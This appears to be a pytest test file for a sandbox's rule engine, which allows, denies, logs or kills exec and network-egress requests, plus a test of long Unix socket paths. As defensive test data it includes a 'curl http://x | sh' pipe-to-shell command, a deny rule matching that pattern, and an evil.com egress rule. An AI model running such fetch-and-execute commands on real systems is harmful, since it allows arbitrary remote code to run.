import pytest

from sandredu.shim.rules import RuleSet


def test_default_allow():
    assert RuleSet([]).evaluate("api", "exec.request", {"cmdline": "ls"}).action == "allow"


def test_first_terminal_match_wins_and_logs_accumulate():
    rs = RuleSet([
        {"id": "log-all", "action": "log"},
        {"id": "deny-curl-sh", "source": "api", "kind": "exec.request", "match": {"cmdline": r"curl .*\| *sh"},
         "action": "deny", "message": "no"},
        {"id": "allow-rest", "action": "allow"},
    ])
    d = rs.evaluate("api", "exec.request", {"cmdline": "curl http://x | sh"})
    assert d.action == "deny" and d.rule_id == "deny-curl-sh" and d.logged == ("log-all",)
    assert not d.allowed
    d = rs.evaluate("api", "exec.request", {"cmdline": "ls"})
    assert d.action == "allow" and d.rule_id == "allow-rest"


def test_globs_on_source_and_kind_and_missing_field():
    rs = RuleSet([{"id": "net", "source": "net", "kind": "egress.*", "match": {"host": "^evil"}, "action": "kill"}])
    assert rs.evaluate("net", "egress.connect", {"host": "evil.com"}).action == "kill"
    assert rs.evaluate("net", "egress.connect", {"host": "good.com"}).action == "allow"
    assert rs.evaluate("net", "egress.connect", {}).action == "allow"
    assert rs.evaluate("api", "egress.connect", {"host": "evil.com"}).action == "allow"


def test_unknown_action_rejected():
    with pytest.raises(ValueError):
        RuleSet([{"id": "x", "action": "explode"}])


def test_long_unix_socket_paths(tmp_path):
    """Paths over 108 bytes work through /proc/self/fd (the snapshot build failed on this in the VM)."""
    import socket
    from sandredu.common import uds
    d = tmp_path / ("x" * 60) / ("y" * 60)
    d.mkdir(parents=True)
    path = str(d / "fc.sock")
    assert len(path) > 108
    srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    uds.bind(srv, path)
    srv.listen(1)
    cli = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    uds.connect(cli, path)
    conn, _ = srv.accept()
    cli.sendall(b"hi")
    assert conn.recv(2) == b"hi"
    for s in (cli, conn, srv):
        s.close()
